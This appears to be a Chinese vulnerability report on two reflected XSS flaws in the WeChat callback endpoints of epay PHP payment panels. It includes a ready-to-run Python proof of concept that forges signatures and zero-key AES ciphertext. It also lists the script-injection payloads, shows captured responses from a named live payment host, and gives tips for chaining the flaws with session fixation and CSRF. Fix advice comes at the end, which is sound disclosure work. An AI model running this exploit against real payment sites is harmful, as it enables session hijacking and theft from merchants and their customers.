# epay 微信回调入口反射型输出编码缺口（两个独立反射点）

## 一句话
epay 系支付面板的两个微信回调入口，把攻击者可控内容原样写进 `Content-Type: text/html; charset=UTF-8` 的响应，无 HTML 实体编码、无 `Content-Security-Policy`：

| # | 入口 | 可控点 | 源码落点 | 回显形态 |
|---|------|--------|----------|----------|
| A | `GET /paypage/wxapplet.php` | `$_GET['echostr']` | `includes/lib/wechat/WeWorkMsg.php:24` `if($wx) exit($_GET['echostr']);`（由 `paypage/wxapplet.php:10` 传入 `verifyURL(true)`） | 原文整体输出，前后无包裹 |
| B | `GET /wework.php` | `echostr`（AES 密文） | `WeWorkMsg.php:25-27` 解密后 `exit($msg)`（`wework.php` 里 `isset($_GET['echostr'])` → `verifyURL()`） | 解密后的整段 XML 原文输出，内含的 `<svg/onload=...>` 不被转义 |

两处的门控（`WeWorkMsg` 的 sha1 签名 + `WechatCrypt` 的 AES-256-CBC）在空密钥部署下形同不存在：
- `$conf['wxappkf_token']` / `['wework_token']` 为空串 → 签名 `sha1(sort([enc, '', ts, nonce]))` 本地可算；
- `$conf['wxappkf_aeskey']` / `['wework_aeskey']` 为空串 → `base64_decode(''.'=')` 得空串，openssl 对 key/iv 补零 = AES-256-CBC 全零 key + 全零 iv，可本地构造/解密任意报文（该绕过单独见 `epay-weworkmsg-empty-token-aeskey-bypass`）。

## 前置条件
1. 目标为 epay / maajiko-Epay 系 PHP 支付面板（根目录有 `wework.php`、`paypage/wxapplet.php`）。
2. token 与 EncodingAESKey 为空串（本类部署常态；install.sql 无默认值，admin 端只在展示层生成不落库）。
3. **必须直连**：`curl -sk --noproxy '*'`。走平台/本机代理会 TLS EOF 或改写响应体，是这类目标最大的假阴性来源。
4. 无账号 / 无 Cookie / 无 Referer。

## 复现（脚本，已验证可直接跑）

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""epay 微信回调入口 output encoding 反射探针 / PoC"""
import base64, hashlib, struct, subprocess, sys, time, urllib.parse

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

def sign(msg_encrypt, token, timestamp, nonce):
    # WeWorkMsg::getSignature —— sort(SORT_STRING) 后 sha1(implode)
    a = [msg_encrypt, token, str(timestamp), str(nonce)]
    a.sort()
    return hashlib.sha1("".join(a).encode()).hexdigest()

def pkcs7(data, block=32):
    pad = block - (len(data) % block)
    return data + bytes([pad]) * pad

def build_ciphertext(xml_bytes, key=b"\x00"*32, iv=b"\x00"*16, appid=b"wxprobeappid"):
    # WechatCrypt 结构：random(16) + pack('N', len(xml)) + xml + appid，PKCS7(32)，AES-256-CBC
    from Crypto.Cipher import AES
    plain = b"0123456789abcdef" + struct.pack("N", len(xml_bytes)) + xml_bytes + appid
    return base64.b64encode(AES.new(key, AES.MODE_CBC, iv).encrypt(pkcs7(plain))).decode()

def http(url):
    raw = subprocess.run(["curl", "-sk", "--noproxy", "*", "-m", "20", "-A", UA,
                          "-D", "-", "-w", "__META__%{http_code} %{size_download}", url],
                         capture_output=True).stdout
    raw, _, meta = raw.rpartition(b"__META__")
    head, _, body = raw.partition(b"\r\n\r\n")
    return head.decode("latin-1", "replace"), body, meta.decode().strip()

host = sys.argv[1].rstrip("/")
payload = sys.argv[sys.argv.index("--payload")+1] if "--payload" in sys.argv \
          else "<svg/onload=alert(document.domain)>"

# 0) 阴性对照：不带合法签名必须被门拦下（200/18B「签名验证失败」）
print(http("%s/paypage/wxapplet.php?echostr=probe&msg_signature=%s&timestamp=1&nonce=2" % (host, "0"*40)))

ts = int(time.time()); nonce = "n0nce%d" % (ts % 100000)

# A) wxapplet.php：echostr 原文 exit
sg = sign(payload, "", ts, nonce)
h, b, m = http("%s/paypage/wxapplet.php?echostr=%s&msg_signature=%s&timestamp=%d&nonce=%s"
               % (host, urllib.parse.quote(payload, safe=""), sg, ts, nonce))
print("[A]", m, [l for l in h.splitlines() if l.lower().startswith("content-type")], repr(b))
print("    REFLECTED:", payload.encode() in b)

time.sleep(2)

# B) wework.php：echostr 走 verifyURL(false)，零密钥密文解密后整体 echo
xml = ('<xml><ToUserName><![CDATA[gh_probe]]></ToUserName><MsgType><![CDATA[event]]></MsgType>'
       '<Event><![CDATA[kf_msg_or_event]]></Event><OpenKfId><![CDATA[%s]]></OpenKfId></xml>' % payload).encode()
enc = build_ciphertext(xml)
ts2 = int(time.time()); sg2 = sign(enc, "", ts2, nonce)
h2, b2, m2 = http("%s/wework.php?echostr=%s&msg_signature=%s&timestamp=%d&nonce=%s"
                  % (host, urllib.parse.quote(enc, safe=""), sg2, ts2, nonce))
print("[B]", m2, [l for l in h2.splitlines() if l.lower().startswith("content-type")], repr(b2)[:400])
print("    REFLECTED:", payload.encode() in b2)
```

## 实测回显（pay.bei-bei.com，2026-11-12）
```
[0] 阴性对照 -> 200 18 b'\xe7\xad\xbe\xe5\x90\x8d\xe9\xaa\x8c\xe8\xaf\x81\xe5\xa4\xb1\xe8\xb4\xa5'   # 「签名验证失败」
[A] GET wxapplet.php echostr -> 200 35
    content-type: ['content-type: text/html; charset=UTF-8']
    body repr: b'<svg/onload=alert(document.domain)>'
    REFLECTED: True
[B] GET wework.php echostr(decrypt echo) -> 200 218
    content-type: ['content-type: text/html; charset=UTF-8']
    body repr: b'\x00\x00\x00\x00<xml><ToUserName><![CDATA[gh_probe]]></ToUserName><MsgType><![CDATA[event]]></MsgType><Event><![CDATA[kf_msg_or_event]]></Event><OpenKfId><![CDATA[<svg/onload=alert(document.domain)>]]></OpenKfId></xml>wxprobeappid'
    REFLECTED: True
```
另一发对照：`echostr=<script>alert(document.domain)</script>` → 200 / **39B**，响应体逐字节等于 payload。
两处响应头均无 `content-security-policy`（只有 `x-content-type-options: nosniff`）。

## 判据（缺一不可）
1. HTTP 200 且 `Content-Type: text/html`；响应体里 payload 逐字出现，`&lt;` / `&gt;` 计数为 0。
2. **阴性对照**：`msg_signature=40×0` → 200/18B「签名验证失败」，证明门仍然在、回显来自用户输入而非固定文案。
3. **良性对照**：换普通字符串（如 `probe221`）同位置等长回显，进一步排除固定文案。
4. 记录响应体**原始字节**（`repr()`/`xxd`），不要肉眼判断长度。

## 常见失败原因
1. **走了代理/mitm** → TLS EOF 或响应被改写，全阴性。必须 `--noproxy '*'`。
2. **token 非空** → 自算签名对不上，落「签名验证失败」（18B）。此时不要判「无漏洞」，只是密钥没空，该反射点仍在但需要凭据才能触发。
3. **aeskey 非空 / 长度非 43** → `openssl_decrypt` 失败，落「消息解密失败」（18B），B 点走不通。
4. **响应里出现 `&lt;`** → 目标已打 `htmlspecialchars` 补丁，该点已修复，收工。
5. **POST /wework.php 返「消息内容异常」** → 本部署实测该 POST 分支（`$msg['MsgType']` 判断前的解密结果）不产出可解析 XML，属部署差异；改用 **GET `?echostr=<密文>`** 分支（`verifyURL(false)` 解密后整段 echo），同样可回显且不经过任何业务判断。见下节。

## 已证否/注意（本部署实测，避免重复投入）
- **POST `/wework.php`（正文 `<xml><Encrypt><![CDATA[...]]></Encrypt></xml>`）在本目标恒返 18B「消息内容异常」**，尝试过 rand16+len+xml+appid 标准结构、纯 rand16+xml、裸 xml 三种明文布局，全部同结果；`OpenKfId` 拼接分支（`wework.php:26`）在本部署**未能复现**。等价且更强的是 GET `?echostr=` 解密回显（整段 XML 原文输出，连 `<svg/onload=...>` 一起落地）。
- 空 body POST → 21B「消息体解析失败」；带任意 `Encrypt` 但错签名 → 18B「签名验证失败」。这两个文案可用来区分「门」与「解密/解析」两级，是做基线的好锚点。
- `wework.php?echostr=` 的响应里带 4 个 `\x00` 前缀与尾部 appid，说明部署版的解密返回包含结构头尾，不影响判据（payload 原样在其中）。

## 危害与边界（不夸大）
- 纯**反射型**：需诱导受害者点击构造好的链接；无存储、无需登录、链接可批量投递。
- 落点在该支付域，若同域存在商户门户/收银台等敏感页面，可在受害者身份下读页面、发同站请求；本任务同域另有 `PHPSESSID` 会话固定原语（`/user/openid.php?sid=`）与多处不校验 CSRF 的 ajax act，两者在浏览器层可组合。
- 本条判据止于「服务端未编码 + 标签原样落地」，未在真实浏览器验证弹窗，定级 medium。

## 修复建议
1. `wxapplet.php` / `wework.php` 的回调响应统一改 `Content-Type: text/plain; charset=UTF-8`（微信回调本就只认纯文本 echostr）。
2. 若必须输出 HTML，用 `htmlspecialchars($_GET['echostr'], ENT_QUOTES, 'UTF-8')`，并对 `$kfid` 同样处理。
3. 回调/错误页统一加 `Content-Security-Policy: default-src 'none'; frame-ancestors 'none'`。
4. 根治空密钥：部署时强制校验 token 非空、EncodingAESKey 为 43 字符，为空则让回调入口直接 500，不要以空密钥运行。